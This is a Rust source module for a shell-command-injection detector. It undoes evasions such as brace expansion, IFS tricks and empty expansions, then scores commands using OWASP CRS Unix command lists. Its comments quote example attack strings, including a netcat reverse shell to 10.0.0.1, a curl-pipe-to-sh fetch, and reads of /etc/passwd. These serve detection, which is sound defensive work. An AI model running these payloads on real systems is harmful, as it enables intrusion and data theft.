//! Shell command analysis: undoes common shell evasions, splits a value into the
//! commands a shell would run and recognises Unix command names from the OWASP CRS
//! `unix-shell.data` list (Apache-2.0, see `data/crs/README.md`).
//!
//! A command word on its own is weak evidence ("Hello; find attached"). What scores
//! high is a command word in a position a shell would execute it (after `;`, `|`, `&`,
//! a newline, a backtick or `$(`) together with shell-shaped arguments (`-x` flags,
//! paths, `$variables`, redirections).
//!
//! `cmd.exe` and PowerShell take the same separators (`&`, `|`, `&&`, `;` in PowerShell),
//! so Windows tools are recognised the same way, with Windows arguments (`/flag`,
//! `c:\path`).
//!
//! `words.rs` holds the command and file tables and `chars.rs` the byte classes a word
//! is read with; `normalize.rs` undoes the evasions, `command.rs` reads the command a
//! segment starts with, `glob.rs` resolves wildcard paths, `windows.rs` reads Windows
//! arguments, and `scan.rs` splits a value into commands and scores them.

use std::collections::HashSet;

use regex::Regex;

mod chars;
mod command;
mod glob;
mod normalize;
mod scan;
#[cfg(test)]
mod tests;
mod windows;
mod words;

use chars::file_chars;
use command::Command;
use words::{
    DANGEROUS, DANGEROUS_WINDOWS, DOWNLOADERS, EXTRA, PROBES, READERS, WINDOWS, WINDOWS_LONG,
};

/// Kinds of symbol a command line in random text holds at most: `nc -e /bin/sh
/// 10.0.0.1 4444` holds three (`-`, `/`, `.`), `$(curl -s http://x/a.sh|sh)` five; thirty
/// characters of random text about ten.
const LINE_SYMBOLS: usize = 5;
/// Longest command line read after a separator, `$(` or a backtick in random text.
const LINE_LEN: usize = 256;

pub(crate) struct Shell {
    commands: HashSet<String>,
    /// The same names sorted, so a wildcard resolves to the same command every time.
    sorted: Vec<String>,
    dangerous: HashSet<&'static str>,
    ifs: Regex,
    brace: Regex,
    class: Regex,
    empty_expansion: Regex,
    unset_variable: Regex,
    ansi_string: Regex,
    assignment: Regex,
    variable: Regex,
    windows_for: Regex,
    windows_if: Regex,
    windows_if_weak: Regex,
    function_definition: Regex,
}

impl Shell {
    pub(crate) fn new() -> Self {
        let mut commands: HashSet<String> = include_str!("../../data/crs/unix-shell.data")
            .lines()
            .filter_map(|l| l.trim().strip_prefix("bin/"))
            .map(str::to_ascii_lowercase)
            .collect();
        commands.extend(
            include_str!("../../data/crs/unix-shell-builtins.data")
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty() && !l.starts_with('#'))
                .map(str::to_ascii_lowercase),
        );
        commands.extend(EXTRA.iter().map(|s| s.to_string()));
        // dangerous names first: `/???/??` may run `sh` as well as `id`
        let mut sorted: Vec<String> = commands.iter().cloned().collect();
        sorted.sort_by_key(|c| (!DANGEROUS.contains(&c.as_str()), c.clone()));
        // Windows names are commands too, but not in the Unix directories wildcards
        // resolve in
        commands.extend(WINDOWS.iter().chain(WINDOWS_LONG).map(|s| s.to_string()));
        Self {
            commands,
            sorted,
            dangerous: DANGEROUS.iter().chain(DANGEROUS_WINDOWS).copied().collect(),
            ifs: Regex::new(r"\$\{ifs[^}]*\}|\$ifs\b").unwrap(),
            // {cat,/etc/passwd} → cat /etc/passwd · {l,-lh}s → ls -lhs (with the word's
            // prefix and suffix, as Bash expands it)
            brace: Regex::new(r"([^\s{};|&()`]*)\{([^{}\s,]*,[^{}\s]*)\}([^\s{};|&()`]*)")
                .unwrap(),
            // pa[s]swd → passwd
            class: Regex::new(r"\[(\w)\]").unwrap(),
            // c$()at, c${u}at, c$@at, pi``ng, pi<()ng → cat, ping: empty expansions and
            // unset braced variables
            empty_expansion: Regex::new(r"\$\(\s*\)|\$\{\w*\}|\$[@*]|``|[<>]\(\s*\)").unwrap(),
            // curl$u, /etc$u/passwd → curl, /etc/passwd: an unset variable glued to a word
            unset_variable: Regex::new(r"([a-z0-9_./-])\$[a-z_][a-z0-9_]*").unwrap(),
            // $'whoami', $"whoami": ANSI-C and locale strings are strings
            ansi_string: Regex::new(r#"\$(['"])"#).unwrap(),
            // `c=cat;`, `a='/etc'&&`, `alias a=curl&`: a variable or alias set in the value
            assignment: Regex::new(
                r#"(?:^|[;&|\n(`]\s*)(alias\s+(?:[-+]\S*\s+)*)?(['"]?[^\s=;&|'"`$]+['"]?)=('[^']*'|"[^"]*"|[^\s;&|`]*)"#,
            )
            .unwrap(),
            variable: Regex::new(r"\$\{?([a-z_][a-z0-9_]*)\}?").unwrap(),
            windows_for: Regex::new(
                r#"\bfor(\s*/[dflr]\b[^%]*)?\s*%%?[^\s]+\s+in\s*\(.*\)\s*do\b"#,
            )
            .unwrap(),
            windows_if: Regex::new(
                r#"\bif(\s+/i)?(\s+not)?\s+(exist\s|errorlevel\s|defined\s|cmdextversion\s|[^&|;]*\s(equ|neq|lss|leq|gtr|geq)\s|[^&|;]*%[^%\s]*%?[^&|;]*==|\S+\s*==\s*\S+\s+(echo|goto|call|exit|set|cmd)\b)"#,
            )
            .unwrap(),
            windows_if_weak: Regex::new(r#"\bif\s+(\(|"|%)"#).unwrap(),
            // `f(){ … }`, `:(){ … }`: a shell function definition, its name and body
            function_definition: Regex::new(r"([^\s(){};|&`$=]+)\s*\(\s*\)\s*\{([^{}]{0,200})\}")
                .unwrap(),
        }
    }

    /// Whether the command `c`, found in random text (`crate::noise`), is one an injection
    /// runs. Random text spells names of one to three letters between separators by
    /// chance (`(ss)`, `;w>j|`, `&ar;`, `(dd)`, `` `rm ?l2…` ``). There a command counts
    /// when its arguments name a system directory (`/etc/passwd`) or wildcards hide it;
    /// otherwise a name that short counts only if it is a probe (`id`, `ls`, `pwd`: what
    /// shows something on its own) or, with arguments or as the whole of a substitution
    /// (`whole`: `$(sh)` runs what the program reads), a dangerous command (`sh`, `nc`,
    /// `rm`), a downloader, a Windows tool or a reader (`cat`, `od`, `ps`). Alone in a
    /// segment, those run nothing an attacker sees (`;su;`, `|nc)`).
    fn runs_in_noise(&self, c: &Command, whole: bool) -> bool {
        let n = c.name.as_str();
        c.system_path
            || c.globbed
            || c.glob_file
            || n.len() >= 4
            || PROBES.contains(&n)
            || ((!c.bare || whole)
                && (self.dangerous.contains(n)
                    || [DOWNLOADERS, WINDOWS, READERS]
                        .iter()
                        .any(|l| l.contains(&n))))
    }

    /// Whether random text `v` holds a command line where a separator, `$(` or a backtick
    /// opens one (`;cat /etc/passwd`, `$(id)`, `` x`id` ``): a command that counts there
    /// ([`Self::runs_in_noise`]), the line up to what ends it being a [`command_line`].
    /// Noise after a separator or between backticks reads as a command by chance
    /// (`` `rm ?l2b)-i%w$_aoo:` ``), not as a command line.
    pub(crate) fn command_line_in_noise(&self, v: &str) -> bool {
        let b = v.as_bytes();
        (0..b.len()).any(|i| {
            let (ends, substitution): (&[char], _) = match b[i] {
                b'`' => (&['`'], true),
                b'(' if i > 0 && b[i - 1] == b'$' => (&[')'], true),
                b';' | b'&' | b'|' | b'\n' => (&[';', '&', '|', '\n', '`', ')'], false),
                _ => return false,
            };
            let rest = &v[i + 1..];
            let end = rest.find(ends);
            let line = &rest[..end.unwrap_or(rest.len())];
            let whole = substitution && end.is_some();
            // (a command line holds no `<` or `>`: no redirections to read)
            line.len() <= LINE_LEN
                && command_line(line)
                && (self.command(line, false)).is_some_and(|c| self.runs_in_noise(&c, whole))
        })
    }
}

/// Whether `line` reads as a command line rather than noise: words made of what file
/// names, flags, paths and URLs are made of ([`file_chars`]) between white space and
/// separators, with at most [`LINE_SYMBOLS`] kinds of symbol (`sh -c id`,
/// `cat /etc/passwd|base64`; not `rm ?l2b)-i%w$_aoo:` or `nc -g]j{`).
fn command_line(line: &str) -> bool {
    few_symbols(line)
        && line
            .split(|c: char| c.is_whitespace() || "|;&".contains(c))
            .filter(|w| !w.is_empty())
            .all(file_chars)
}

/// Whether `s` holds at most [`LINE_SYMBOLS`] kinds of symbol.
fn few_symbols(s: &str) -> bool {
    let mut seen = Vec::with_capacity(LINE_SYMBOLS + 1);
    for c in s.chars().filter(|&c| crate::noise::symbol(c)) {
        if !seen.contains(&c) {
            seen.push(c);
            if seen.len() > LINE_SYMBOLS {
                return false;
            }
        }
    }
    true
}
